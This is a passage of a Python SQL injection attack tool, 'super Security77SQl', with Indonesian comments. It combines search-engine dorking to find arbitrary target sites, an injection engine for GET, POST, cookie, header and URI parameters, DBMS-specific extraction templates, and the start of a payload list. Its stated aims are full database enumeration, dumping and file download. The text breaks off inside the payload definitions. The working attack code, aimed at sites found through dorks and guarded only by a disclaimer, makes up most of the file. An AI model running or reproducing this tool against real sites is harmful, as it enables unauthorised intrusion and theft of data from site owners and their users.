#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
super Security77SQl - SQL injection vulnerability scanner with blank-page detection,
fast detection, full enumeration/dump (sqlmap-style), and file download (images, PDFs, etc.).

Blank-page detection (page blank = kandidat SQLi):
  * Saat injeksi tanda kutup (') merusak sintaks SQL, server sering mengembalikan
    halaman kosong (blank), halaman error generik, atau HTTP 500 tanpa pesan detail.
  * Teknik "Break and Repair": ?id=1' -> blank, ?id=1'' -> kembali normal = indikasi kuat SQLi.
  * Deteksi juga mencakup perubahan konten, status HTTP tidak normal, dan time-based delay.

Combines:
  * gsearch-style paginated dork search (bing, ddg, serper, google CSE)
  * security77 / psqli-pro fast detection (keep-alive session + threading)
  * sqlmap-style enumeration: banner, user, db, hostname, dbs, tables,
    columns, dump, dump-all
  * File downloader: grabs images, PDFs, and other files referenced in
    dumped data / vulnerable URLs.

PERINGATAN LEGAL
----------------
Alat ini HANYA untuk pengujian keamanan yang SAH: aset milik sendiri atau
target dengan IZIN TERTULIS (pentest / bug-bounty / lab / CTF).
Penyalahgunaan untuk mengakses sistem tanpa izin adalah ILEGAL.
Tanggung jawab sepenuhnya ada pada pengguna.
"""

import argparse
import base64
import binascii
import csv
import html as html_lib
import json
import mimetypes
import os
import random
import re
import string
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qs, unquote, urljoin, urlsplit, urlunsplit

import requests
from bs4 import BeautifulSoup
from requests.adapters import HTTPAdapter
try:
    from urllib3.util.retry import Retry
except Exception:  # pragma: no cover
    from requests.packages.urllib3.util.retry import Retry
import urllib3
urllib3.disable_warnings()

APP = "super Security77SQl"
VERSION = "3.1-blank-detect-full-dump"

UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0 Safari/537.36")

SKIP_HOSTS = ("google.", "gstatic.", "bing.com", "microsoft.com",
              "duckduckgo.com", "w3.org", "schema.org")

BLOCK_RE = re.compile(r"unusual traffic|captcha|enablejs|just a moment|"
                      r"detected unusual|verify you are human|are you a robot", re.I)

FILE_EXT_RE = re.compile(
    r"\.(jpe?g|png|gif|bmp|webp|svg|ico|pdf|doc|docx|xls|xlsx|ppt|pptx|"
    r"zip|rar|7z|gz|tar|mp4|mp3|avi|mov|wmv|txt|csv|xml|json|zip)(\?|#|$)",
    re.I)

FILELIKE_NAMES = re.compile(
    r"(file|image|img|photo|picture|avatar|document|doc|pdf|blob|binary|data|content|"
    r"attachment|upload|thumb|icon|logo|banner|wallpaper|screenshot|sampul|gambar|berkas)",
    re.I)

BINARY_TYPES = ("BLOB", "TINYBLOB", "MEDIUMBLOB", "LONGBLOB", "BYTEA",
                "BINARY", "VARBINARY", "IMAGE", "OLE OBJECT", "LONG RAW",
                "BYTEA", "RAW", "BFILE")

SYSTEM_DBS = {"information_schema", "mysql", "performance_schema", "sys",
              "pg_catalog", "pg_toast", "sqlite_sequence"}

COMMON_UPLOAD_DIRS = (
    "/uploads/", "/upload/", "/images/", "/image/", "/img/", "/files/",
    "/file/", "/media/", "/assets/", "/storage/", "/public/", "/foto/",
    "/gambar/", "/dokumen/", "/document/", "/docs/", "/attachment/",
    "/attachments/", "/thumbnail/", "/thumbs/", "/photos/", "/photo/",
)

COMMON_WEB_ROOTS = (
    "/var/www/html", "/var/www/html/public", "/var/www/html/web",
    "/var/www/html/site", "/var/www/html/app", "/var/www",
    "/usr/share/nginx/html", "/var/www/html/public_html",
    "/home/www/public_html", "/var/www/vhosts", "/srv/www/htdocs",
)

PRINT_LOCK = threading.Lock()
CONF = {}
CTX = threading.local()
INJECT_COUNT = 0


def current_target():
    return getattr(CTX, "url", "") or ""


# ---------------------------------------------------------------------------
# Terminal colors
# ---------------------------------------------------------------------------
class C:
    enabled = sys.stdout.isatty()
    N = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"
    BL = "\033[94m"; M = "\033[95m"; CY = "\033[96m"; W = "\033[97m"
    GR = "\033[90m"

    @classmethod
    def c(cls, color, text):
        if not cls.enabled:
            return text
        return "%s%s%s" % (color, text, cls.N)


def out(msg=""):
    with PRINT_LOCK:
        sys.stdout.write(msg + "\n")
        sys.stdout.flush()


def ts():
    return time.strftime("%H:%M:%S")


def info(msg):
    out("[%s] [%s] %s" % (ts(), C.c(C.CY, "INFO"), msg))


def good(msg):
    out("[%s] [%s] %s" % (ts(), C.c(C.G, "TEMUAN"), msg))


def warn(msg):
    out("[%s] [%s] %s" % (ts(), C.c(C.Y, "PERINGATAN"), msg))


def err(msg):
    out("[%s] [%s] %s" % (ts(), C.c(C.R, "ERROR"), msg))


def dbg(msg):
    if CONF.get("verbose"):
        out("[%s] [%s] %s" % (ts(), C.c(C.M, "DBG"), msg))


def short_text(text, limit=220):
    s = str(text).replace("\r", " ").replace("\n", " ")
    if len(s) > limit:
        return s[:limit] + "...(dipotong)"
    return s


def log_inject(point, payload, resp, teknik="", catatan=""):
    """Tampilkan setiap payload yang sedang diinjeksikan + hasil responsnya."""
    if not CONF.get("show_inject", True):
        return
    global INJECT_COUNT
    with PRINT_LOCK:
        INJECT_COUNT += 1
        nomor = INJECT_COUNT
    status = resp.status if resp is not None else "-"
    rlen = len(resp.text) if resp is not None and resp.text else 0
    waktu = resp.elapsed if resp is not None else 0.0
    target = current_target()
    label = point.label() if hasattr(point, "label") else str(point)
    tag = (" | teknik=%s" % teknik) if teknik else ""
    extra = (" | %s" % catatan) if catatan else ""
    out("[%s] [%s #%d]%s%s target=%s | %s | payload: %s | HTTP %s | len=%d | %.2fs%s" % (
        ts(), C.c(C.Y, "INJECT"), nomor, tag, extra, target or "-", label,
        C.c(C.W, short_text(payload)), status, rlen, waktu, ""))


def progress_msg(msg):
    out("[%s] [%s] %s" % (ts(), C.c(C.BL, "PROGRES"), msg))


# ---------------------------------------------------------------------------
# Tabel terminal rapi untuk hasil enumerasi / dump
# ---------------------------------------------------------------------------
def _table_chars():
    try:
        enc = getattr(sys.stdout, "encoding", None) or "utf-8"
        "┌─┬┐│├┼┤└┴┘".encode(enc)
        return ("┌", "─", "┬", "┐", "│", "├", "┼", "┤", "└", "┴", "┘")
    except Exception:
        return ("+", "-", "+", "+", "|", "+", "+", "+", "+", "+", "+")


def format_table(headers, rows, align=None, max_col_width=90):
    """Render tabel teks rapi (unicode box, fallback ASCII) dengan warna opsional."""
    tl, hz, tt, tr, vt, ml, mm, mr, bl, bt, br = _table_chars()
    headers = [str(h) for h in headers]
    ncols = len(headers)
    if not ncols:
        return ""
    align = list(align or ["l"] * ncols)
    while len(align) < ncols:
        align.append("l")

    def clean_cell(v):
        s = "" if v is None else str(v)
        s = s.replace("\r", " ").replace("\n", " ").replace("\t", " ")
        s = re.sub(r"\s+", " ", s).strip()
        if max_col_width and len(s) > max_col_width:
            s = s[:max_col_width - 3] + "..."
        return s

    norm_rows = []
    for row in rows or []:
        vals = [clean_cell(c) for c in row]
        if len(vals) < ncols:
            vals += [""] * (ncols - len(vals))
        norm_rows.append(vals[:ncols])

    widths = [len(h) for h in headers]
    for row in norm_rows:
        for i, cell in enumerate(row):
            widths[i] = max(widths[i], len(cell))
    widths = [max(w, 1) for w in widths]

    def border(left, mid, right):
        return left + mid.join(hz * (w + 2) for w in widths) + right

    def pad(cell, width, al):
        if al == "r":
            return " " + cell.rjust(width) + " "
        if al == "c":
            return " " + cell.center(width) + " "
        return " " + cell.ljust(width) + " "

    def join_row(cells):
        return vt + vt.join(cells) + vt

    lines = [C.c(C.GR, border(tl, tt, tr))]
    hdr_cells = [pad(h, widths[i], "c") for i, h in enumerate(headers)]
    hdr_line = join_row(hdr_cells)
    if C.enabled:
        hdr_line = C.c(C.B + C.CY, hdr_line)
    lines.append(hdr_line)
    lines.append(C.c(C.GR, border(ml, mm, mr)))
    for row in norm_rows:
        cells = [pad(row[i], widths[i], align[i]) for i in range(ncols)]
        lines.append(join_row(cells))
    lines.append(C.c(C.GR, border(bl, bt, br)))
    return "\n".join(lines)


def print_table(title, headers, rows, align=None, tag="good", empty_msg=None):
    if title:
        (good if tag == "good" else info)(title)
    if not rows:
        if empty_msg:
            warn(empty_msg)
        return
    out(format_table(headers, rows, align=align))


def blind_progress(label, pos, total, value):
    if not CONF.get("show_inject", True):
        return
    if sys.stdout.isatty() and total > 0:
        sys.stdout.write("\r[%s] [PROGRES] %s: %d/%d (%.0f%%) -> %s" % (
            ts(), label, pos, total, (100.0 * pos / total) if total else 0, value))
        sys.stdout.flush()
    else:
        if pos == 1 or pos == total or pos % 5 == 0:
            out("[%s] [PROGRES] %s: %d/%d -> %s" % (ts(), label, pos, total, value))


def setup_conf(args):
    """Konfigurasi global satu kali (dibaca aman oleh worker thread)."""
    global CONF
    CONF = {
        "verbose": getattr(args, "verbose", False),
        "threads": max(1, int(getattr(args, "threads", 10) or 10)),
        "retries": getattr(args, "retries", 2),
        "timeout": getattr(args, "timeout", 20),
        "delay": getattr(args, "delay_req", 0.0) or 0.0,
        "no_redirect": getattr(args, "no_redirect", False),
        "random_agent": getattr(args, "random_agent", False),
        "user_agent": getattr(args, "user_agent", None),
        "referer": getattr(args, "referer", None),
        "proxy": getattr(args, "proxy", None),
        "level": getattr(args, "level", 1) or 1,
        "parameter": getattr(args, "parameter", None),
        "test_cookie": getattr(args, "test_cookie", False) or (getattr(args, "level", 1) or 1) >= 2,
        "test_ua": getattr(args, "test_ua", False),
        "sleep": getattr(args, "sleep", 5) or 5,
        "tamper": getattr(args, "tamper", None),
        "prefix": getattr(args, "prefix", None),
        "suffix": getattr(args, "suffix", None),
        "dbms": normalize_dbms(getattr(args, "dbms", None)),
        "technique": (getattr(args, "technique", "BEUSTQ") or "BEUSTQ").upper(),
        "risk": getattr(args, "risk", 1) or 1,
        "thorough": getattr(args, "thorough", False),
        "blitz": getattr(args, "blitz", False),
        "show_inject": not getattr(args, "quiet", False),
        "download_files": getattr(args, "download_files", False),
        "download_all_files": getattr(args, "download_all_files", False),
        "no_files": getattr(args, "no_files", False),
        "include_system_dbs": getattr(args, "include_system_dbs", True),
        "max_rows": getattr(args, "max_rows", 0) or 0,
        "blob_chunk": getattr(args, "blob_chunk", 2048) or 2048,
        "file_read_threads": max(1, int(getattr(args, "file_read_threads", 10) or 10)),
        "max_cell_len": int(getattr(args, "max_cell_len", 2 * 1024 * 1024) or (2 * 1024 * 1024)),
        "db": getattr(args, "db", None),
        "tbl": getattr(args, "tbl", None),
        "col": getattr(args, "col", None),
        "where": getattr(args, "where", None),
        "dump_start": getattr(args, "dump_start", 0) or 0,
        "dump_stop": getattr(args, "dump_stop", None),
        "auth": None,
        "output_dir": getattr(args, "output_dir", "output"),
        "waf_vendors": None,
    }
    return CONF


def normalize_dbms(name):
    if not name:
        return None
    low = str(name).strip().lower()
    aliases = {
        "mysql": "MySQL", "mariadb": "MariaDB", "drizzle": "MySQL", "tidb": "MySQL",
        "postgres": "PostgreSQL", "postgresql": "PostgreSQL", "pgsql": "PostgreSQL",
        "mssql": "Microsoft SQL Server", "sqlserver": "Microsoft SQL Server",
        "microsoft sql server": "Microsoft SQL Server", "oracle": "Oracle",
        "sqlite": "SQLite", "sqlite3": "SQLite",
    }
    if low in aliases:
        return aliases[low]
    for k in ("MySQL", "MariaDB", "PostgreSQL", "Microsoft SQL Server", "Oracle", "SQLite"):
        if k.lower() == low:
            return k
    return name


# ---------------------------------------------------------------------------
# Dotenv loader
# ---------------------------------------------------------------------------
def load_dotenv():
    if os.path.exists(".env"):
        try:
            for line in open(".env", encoding="utf-8", errors="ignore"):
                line = line.strip()
                if "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    os.environ.setdefault(k.strip(), v.strip().strip("'\" "))
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Search engines (gsearch style)
# ---------------------------------------------------------------------------
def clean_url(url):
    p = urlparse(url)
    if p.scheme not in ("http", "https") or not p.netloc:
        return None
    host = p.netloc.lower()
    if any(h in host for h in SKIP_HOSTS):
        return None
    return url


def decode_bing(href):
    if "bing.com/ck/a" in href:
        u = parse_qs(urlparse(href).query).get("u", [""])[0]
        u = u[2:] if u.startswith("a1") else u
        try:
            return base64.urlsafe_b64decode(u + "=" * (-len(u) % 4)).decode("utf-8", "replace")
        except Exception:
            return href
    return href


def get_bing(q, page):
    return requests.get("https://www.bing.com/search", params={
        "q": q, "first": 1 + 10 * (page - 1), "count": 10, "setlang": "en"},
        headers={"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"}, timeout=20)


def parse_bing(html):
    soup = BeautifulSoup(html, "html.parser")
    res = []
    for li in soup.select("li.b_algo"):
        a = li.select_one("h2 a[href]")
        if a:
            res.append((decode_bing(a["href"]), a.get_text(" ", strip=True)))
    return res


def get_ddg(q, page):
    return requests.post("https://html.duckduckgo.com/html/",
                         data={"q": q, "s": 30 * (page - 1)},
                         headers={"User-Agent": UA}, timeout=20)


def parse_ddg(html):
    soup = BeautifulSoup(html, "html.parser")
    res = []
    for a in soup.select("a.result__a[href]"):
        href = a["href"]
        if "uddg=" in href:
            href = unquote(parse_qs(urlparse(href).query).get("uddg", [""])[0])
        res.append((href, a.get_text(" ", strip=True)))
    return res


def api_serper(q, page):
    key = os.environ.get("SERPER_API_KEY")
    if not key:
        raise RuntimeError("SERPER_API_KEY not set")
    r = requests.post("https://google.serper.dev/search",
                      headers={"X-API-KEY": key, "Content-Type": "application/json"},
                      json={"q": q, "page": page, "num": 10}, timeout=25)
    if r.status_code in (401, 403):
        raise RuntimeError("serper: bad key")
    r.raise_for_status()
    return [(i["link"], i.get("title", "")) for i in r.json().get("organic", [])]


def api_google(q, page):
    key, cx = os.environ.get("GOOGLE_API_KEY"), os.environ.get("GOOGLE_CSE_ID")
    if not (key and cx):
        raise RuntimeError("GOOGLE_API_KEY / GOOGLE_CSE_ID not set")
    r = requests.get("https://www.googleapis.com/customsearch/v1", params={
        "key": key, "cx": cx, "q": q,
        "start": 1 + 10 * (page - 1), "num": 10}, timeout=25)
    if r.status_code == 429:
        raise RuntimeError("CSE quota hit (free: 100 queries/day)")
    if r.status_code == 403:
        raise RuntimeError("CSE: forbidden (key/cx wrong or API not enabled)")
    r.raise_for_status()
    return [(i["link"], i.get("title", "")) for i in r.json().get("items", [])]


ENGINES = {"serper": ("api", api_serper), "google": ("api", api_google),
           "bing": ("html", get_bing), "ddg": ("html", get_ddg)}
PARSERS = {"bing": parse_bing, "ddg": parse_ddg}


def pick_engine():
    if os.environ.get("SERPER_API_KEY"):
        return "serper"
    if os.environ.get("GOOGLE_API_KEY") and os.environ.get("GOOGLE_CSE_ID"):
        return "google"
    return "bing"


def dork_search(query, site, start, end, engine, delay, out_file):
    load_dotenv()
    engine = pick_engine() if engine == "auto" else engine
    if end > 10:
        print("note: engines cap at ~10 pages; asking %d-%d, loop stops on first empty page" % (start, end))

    q = "site:%s %s" % (site, query) if site else query
    kind, fn = ENGINES[engine]
    seen, rows = set(), []
    for page in range(start, end + 1):
        try:
            if kind == "api":
                items = fn(q, page)
            else:
                r = fn(q, page)
                if r.status_code != 200:
                    print("page %d: HTTP %d (%s), stop" % (page, r.status_code, engine))
                    break
                if BLOCK_RE.search(r.text[:20000]):
                    print("page %d: blocked/CAPTCHA page (%s) - stop" % (page, engine))
                    break
                items = PARSERS[engine](r.text)
        except Exception as e:
            print("page %d: %s - stop" % (page, e))
            break
        if not items:
            print("page %d: no results, stop" % page)
            break
        fresh = 0
        for url, title in items:
            url = clean_url(url)
            if url and url not in seen:
                seen.add(url)
                rows.append({"page": page, "url": url, "title": title, "engine": engine})
                fresh += 1
        print("page %d: %d results, %d new (total %d)" % (page, len(items), fresh, len(rows)))
        if fresh == 0:
            print("page repeated/exhausted, stop")
            break
        time.sleep(delay)

    if out_file.endswith(".txt"):
        with open(out_file, "w", encoding="utf-8") as f:
            f.write("\n".join(r["url"] for r in rows) + "\n")
    else:
        with open(out_file, "w", encoding="utf-8") as f:
            json.dump(rows, f, indent=2)
    print("\n%d unique URLs -> %s" % (len(rows), out_file))
    return [r["url"] for r in rows]


# ---------------------------------------------------------------------------
# HTTP Requester: satu sesi keep-alive + pooling (security77 / psqli-pro gaya)
# ---------------------------------------------------------------------------
class Point:
    def __init__(self, place, name, value):
        self.place = place      # GET / POST / COOKIE / HEADER / URI
        self.name = name
        self.value = value

    def label(self):
        return "%s parameter '%s'" % (self.place, self.name)


class Finding:
    def __init__(self, point):
        self.point = point
        self.techniques = {}      # 'E'/'B'/'T'/'U'/'S' -> dict(...)
        self.dbms = None

    def add(self, tech, **kw):
        self.techniques[tech] = kw

    def vulnerable(self):
        return bool(self.techniques)


TECH_NAME = {
    "B": "boolean-based blind",
    "E": "error-based",
    "U": "UNION query",
    "T": "time-based blind",
    "S": "stacked queries",
    "H": "blank-page detection (kandidat SQLi)",
}

HEXDIG = set("0123456789abcdefABCDEF")
_SAFE = set(string.ascii_letters + string.digits + "-_.~(),")


def rnd_int(a=1000, b=9999):
    return random.randint(a, b)


def rnd_str(n=6):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def to_hex(s):
    return "".join("%02x" % b for b in s.encode("utf-8", "surrogatepass"))


def smart_encode(v):
    out_chars = []
    i = 0
    L = len(v)
    while i < L:
        c = v[i]
        if c == "%" and i + 2 < L and v[i + 1] in HEXDIG and v[i + 2] in HEXDIG:
            out_chars.append(v[i:i + 3]); i += 3; continue
        if c in _SAFE:
            out_chars.append(c)
        elif c == " ":
            out_chars.append("+")
        else:
            o = ord(c)
            if o < 128:
                out_chars.append("%%%02X" % o)
            else:
                out_chars.append("".join("%%%02X" % b for b in c.encode("utf-8")))
        i += 1
    return "".join(out_chars)


def build_query(pairs):
    return "&".join("%s=%s" % (smart_encode(k), smart_encode(v)) for k, v in pairs)


def normalize_text(t, limit=20000):
    if not t:
        return ""
    t = t[:limit]
    t = re.sub(r"\s+", " ", t)
    t = re.sub(r"0x[0-9a-fA-F]{6,}", "", t)
    t = re.sub(r"[0-9a-fA-F]{16,}", "", t)
    t = re.sub(r"\d{2,}", "", t)
    t = re.sub(r"(?i)(csrf|token|nonce|time|date|session)[^<>&\"\']{0,40}", "", t)
    return t


def ratio(a, b):
    try:
        from difflib import SequenceMatcher
        return SequenceMatcher(None, a, b).quick_ratio()
    except Exception:
        return 1.0 if a == b else 0.0


def is_blank_text(t):
    """True bila respons benar-benar kosong / hanya whitespace / HTML tanpa teks."""
    if not t:
        return True
    if not t.strip():
        return True
    s = re.sub(r"(?is)<(script|style)\b[^>]*>.*?</\1>", " ", t)
    s = re.sub(r"(?s)<!--.*?-->", " ", s)
    s = re.sub(r"(?s)<[^>]+>", " ", s)
    s = html_lib.unescape(s)
    return not re.sub(r"\s+", "", s)


def extract_title(t):
    m = re.search(r"<title[^>]*>(.*?)</title>", t or "", re.I | re.S)
    return (m.group(1).strip()[:80]) if m else ""


def guess_ext_from_bytes(data):
    if not data:
        return ".bin"
    sigs = [
        (b"\xFF\xD8\xFF", ".jpg"),
        (b"\x89PNG\r\n\x1a\n", ".png"),
        (b"GIF87a", ".gif"),
        (b"GIF89a", ".gif"),
        (b"%PDF", ".pdf"),
        (b"PK\x03\x04", ".zip"),
        (b"\x1f\x8b\x08", ".gz"),
        (b"BM", ".bmp"),
        (b"\x00\x00\x01\x00", ".ico"),
        (b"\x00\x00\x02\x00", ".ico"),
        (b"\x49\x49\x2A\x00", ".tif"),
        (b"\x4D\x4D\x00\x2A", ".tif"),
        (b"\x1A\x45\xDF\xA3", ".mkv"),
        (b"\x4F\x67\x67\x53", ".ogg"),
        (b"ID3", ".mp3"),
        (b"\xFF\xFB", ".mp3"),
        (b"\xFF\xF3", ".mp3"),
        (b"fLaC", ".flac"),
        (b"RIFF", ".riff"),
        (b"\x00\x00\x00\x18\x66\x74\x79\x70", ".mp4"),
        (b"\x00\x00\x00\x20\x66\x74\x79\x70", ".mp4"),
        (b"\x52\x61\x72\x21\x1A\x07\x00", ".rar"),
        (b"\x37\x7A\xBC\xAF\x27\x1C", ".7z"),
        (b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1", ".doc"),
        (b"\x25\x21\x50\x53", ".ps"),
    ]
    for sig, ext in sigs:
        if data.startswith(sig):
            if sig == b"RIFF" and len(data) >= 12:
                tag = data[8:12]
                if tag == b"WEBP":
                    return ".webp"
                if tag == b"WAVE":
                    return ".wav"
                if tag == b"AVI ":
                    return ".avi"
            if sig == b"PK\x03\x04":
                # docx/xlsx/pptx juga zip; biarkan pemanggil mempertahankan ekstensi asli
                return ".zip"
            return ext
    head = data[:512].lstrip().lower()
    if head.startswith(b"<svg") or (head.startswith(b"<?xml") and b"<svg" in head):
        return ".svg"
    return ".bin"


def guess_ext_from_name(name):
    if not name:
        return ""
    base = os.path.basename(urlsplit(str(name)).path)
    ext = os.path.splitext(base)[1].lower()
    if re.match(r"^\.[a-z0-9]{1,8}$", ext or ""):
        return ext
    return ""


def looks_binary_bytes(data):
    if not data:
        return False
    if guess_ext_from_bytes(data[:32]) != ".bin":
        return True
    sample = data[:256]
    weird = sum(1 for b in sample if b == 0 or (b < 9) or (13 < b < 32))
    return weird > max(2, len(sample) // 20)


class Resp:
    __slots__ = ("status", "text", "ntext", "length", "elapsed", "title", "headers", "ok")

    def __init__(self, status=0, text="", elapsed=0.0, headers=None, ok=True):
        self.status = status
        self.text = text or ""
        self.ntext = normalize_text(self.text)
        self.length = len(self.text)
        self.elapsed = elapsed
        self.title = extract_title(self.text)
        self.headers = headers or {}
        self.ok = ok


class Requester:
    def __init__(self, url, method="GET", data=None, cookies=None, headers=None):
        parts = urlsplit(url)
        self.scheme = parts.scheme or "http"
        self.netloc = parts.netloc
        self.path = parts.path or "/"
        self.fragment = ""
        self.get_params = parse_qs(parts.query, keep_blank_values=True) if parts.query else {}
        # parse_qs gives lists; normalize to list of tuples
        self.get_params = [(k, v[0] if isinstance(v, list) else v) for k, v in self.get_params.items()]
        self.method = method.upper()
        self.post_params = parse_qs(data, keep_blank_values=True) if data else {}
        self.post_params = [(k, v[0] if isinstance(v, list) else v) for k, v in self.post_params.items()]
        self.raw_data = data if (data and not self.post_params) else None
        self.cookies = parse_qs(cookies.replace(";", "&"), keep_blank_values=True) if cookies else {}
        self.cookies = [(k, v[0] if isinstance(v, list) else v) for k, v in self.cookies.items()]
        self.headers = dict(headers or {})
        self.uri_marker = "*" in (parts.path or "")

        self.session = requests.Session()
        retry = Retry(total=CONF.get("retries", 2), backoff_factor=0.2,
                      status_forcelist=[502, 503, 504], allowed_methods=None)
        ad = HTTPAdapter(pool_connections=CONF.get("threads", 10) + 2,
                         pool_maxsize=CONF.get("threads", 10) * 2 + 4, max_retries=retry)
        self.session.mount("http://", ad)
        self.session.mount("https://", ad)
        self.base_headers = {
            "User-Agent": CONF.get("user_agent") or UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive",
        }
        if CONF.get("referer"):
            self.base_headers["Referer"] = CONF["referer"]
        self.base_headers.update(self.headers)
        self.proxies = {"http": CONF["proxy"], "https": CONF["proxy"]} if CONF.get("proxy") else None
        self.count = 0
        self._cnt_lock = threading.Lock()

    def points(self):
        pts = []
        marked = []
        for k, v in self.get_params:
            if "*" in v:
                marked.append(Point("GET", k, v.replace("*", "")))
        for k, v in self.post_params:
            if "*" in v:
                marked.append(Point("POST", k, v.replace("*", "")))
        if self.raw_data and "*" in self.raw_data:
            marked.append(Point("POST", "#body", ""))
        if "*" in self.path:
            marked.append(Point("URI", "#uri", ""))
        if marked:
            return marked

        for k, v in self.get_params:
            pts.append(Point("GET", k, v))
        if CONF.get("level", 1) >= 1:
            for k, v in self.post_params:
                pts.append(Point("POST", k, v))
        if CONF.get("level", 1) >= 2 or CONF.get("test_cookie"):
            for k, v in self.cookies:
                pts.append(Point("COOKIE", k, v))
        if CONF.get("level", 1) >= 3 and CONF.get("test_ua"):
            pts.append(Point("HEADER", "User-Agent", self.base_headers["User-Agent"]))
        if not pts and not self.post_params:
            seg = self.path.rstrip("/").split("/")[-1]
            if re.search(r"\.(html?|php|asp|aspx|jsp)$", seg, re.I) or re.search(r"\d", seg):
                pts.append(Point("URI", "#path", ""))
        only = CONF.get("parameter")
        if only:
            wanted = {x.strip() for x in str(only).split(",") if x.strip()}
            pts = [pt for pt in pts if pt.name in wanted]
        return pts

    def send(self, point, injected_value, raw=False):
        enc = (lambda x: x) if raw else smart_encode
        get_params = list(self.get_params)
        post_params = list(self.post_params)
        cookies = list(self.cookies)
        headers = dict(self.base_headers)
        if CONF.get("random_agent"):
            headers["User-Agent"] = random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
                "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
                UA,
            ])
        path = self.path

        def build(lst, target):
            chunks = []
            for k, v in lst:
                if target and k == point.name:
                    chunks.append("%s=%s" % (smart_encode(k), enc(injected_value)))
                else:
                    chunks.append("%s=%s" % (smart_encode(k), smart_encode(v)))
            return "&".join(chunks)

        query = build(get_params, point.place == "GET")
        body = None
        if self.method == "POST" or post_params or self.raw_data:
            if self.raw_data is not None:
                body = self.raw_data
                if point.place == "POST" and "*" in self.raw_data:
                    body = self.raw_data.replace("*", enc(injected_value))
            else:
                body = build(post_params, point.place == "POST")

        if point.place == "COOKIE":
            cj = "; ".join("%s=%s" % (k, (enc(injected_value) if k == point.name else v)) for k, v in cookies)
            if cj:
                headers["Cookie"] = cj
        elif cookies:
            headers["Cookie"] = "; ".join("%s=%s" % (k, v) for k, v in cookies)

        if point.place == "HEADER":
            headers[point.name] = injected_value
        if point.place == "URI":
            if "*" in path:
                path = path.replace("*", enc(injected_value))
            else:
                path = path + enc(injected_value)

        url = urlunsplit((self.scheme, self.netloc, path, query, ""))
        method = "POST" if (body is not None and self.method == "POST") else self.method
        if body is not None and method == "GET":
            method = "POST"
        if method == "POST" and body is not None and "Content-Type" not in headers:
            headers["Content-Type"] = "application/x-www-form-urlencoded"

        if CONF.get("delay"):
            time.sleep(CONF["delay"])

        with self._cnt_lock:
            self.count += 1
        try:
            t0 = time.time()
            r = self.session.request(
                method, url,
                data=body if method == "POST" else None,
                headers=headers,
                timeout=CONF.get("timeout", 20),
                allow_redirects=not CONF.get("no_redirect", False),
                verify=False,
                proxies=self.proxies,
            )
            el = time.time() - t0
            return Resp(r.status_code, r.text, el, dict(r.headers), ok=True)
        except requests.exceptions.Timeout:
            return Resp(0, "", CONF.get("timeout", 20), {}, ok=False)
        except Exception as e:
            dbg("request error: %s" % e)
            return Resp(0, "", 0.0, {}, ok=False)


# ---------------------------------------------------------------------------
# DBMS dialects (enumerasi & blind)
# ---------------------------------------------------------------------------
DIALECTS = {
    "MySQL": {
        "substr": "MID(({q}),{i},{n})",
        "ascii": "ASCII(MID(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"XPATH syntax error: '~?([^']*)'", r"~([^~'<]{1,60})~", r"Duplicate entry '([^']*?)1?' for key"],
    },
    "MariaDB": {"substr": "MID(({q}),{i},{n})", "ascii": "ASCII(MID(({q}),{i},1))",
                "length": "LENGTH(({q}))", "err_grep": [r"XPATH syntax error: '~?([^']*)'", r"~([^~'<]{1,60})~"]},
    "PostgreSQL": {
        "substr": "SUBSTRING(({q}) FROM {i} FOR {n})",
        "ascii": "ASCII(SUBSTRING(({q}) FROM {i} FOR 1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r'invalid input syntax for (?:type )?integer: "([^"]*)"',
                     r'invalid input syntax for (?:type )?numeric: "([^"]*)"',
                     r"~([^~'<]{1,120})~"],
    },
    "Microsoft SQL Server": {
        "substr": "SUBSTRING(({q}),{i},{n})",
        "ascii": "ASCII(SUBSTRING(({q}),{i},1))",
        "length": "LEN(({q}))",
        "err_grep": [r"converting the (?:varchar|nvarchar) value '([^']*)'",
                     r"Conversion failed when converting[^']*'([^']*)'",
                     r"~([^~'<]{1,120})~"],
    },
    "Oracle": {
        "substr": "SUBSTR(({q}),{i},{n})",
        "ascii": "ASCII(SUBSTR(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"~([^~'<]{1,120})~", r"ORA-\d+:[^\n]*?'([^']*)'"],
    },
    "SQLite": {
        "substr": "SUBSTR(({q}),{i},{n})",
        "ascii": "UNICODE(SUBSTR(({q}),{i},1))",
        "length": "LENGTH(({q}))",
        "err_grep": [r"~([^~'<]{1,120})~"],
    },
}
DIALECTS["Drizzle"] = DIALECTS["MySQL"]
DIALECTS["TiDB"] = DIALECTS["MySQL"]


def dialect_for(dbms):
    if not dbms:
        return DIALECTS["MySQL"]
    return DIALECTS.get(dbms, DIALECTS["MySQL"])


# ---------------------------------------------------------------------------
# Payloads (default bawaan jika payloads.json tidak ada)
# ---------------------------------------------------------------------------
DEFAULT_PAYLOADS = {
    "boundaries": [
        {"prefix": "", "suffix": "", "level": 1},
        {"prefix": "", "suffix": "-- -", "level": 1},
        {"prefix": "'", "suffix": "-- -", "level": 1},
        {"prefix": "'", "suffix": "#", "level": 2},
        {"prefix": '"', "suffix": "-- -", "level": 2},
        {"prefix": "')", "suffix": "-- -", "level": 3},
    ],
    "heuristic_probes": ["'", '"', "')", "';", "`"],
    "boolean": [
        {"true": "[P] AND [RND]=[RND][S]", "false": "[P] AND [RND]=[RND2][S]"},
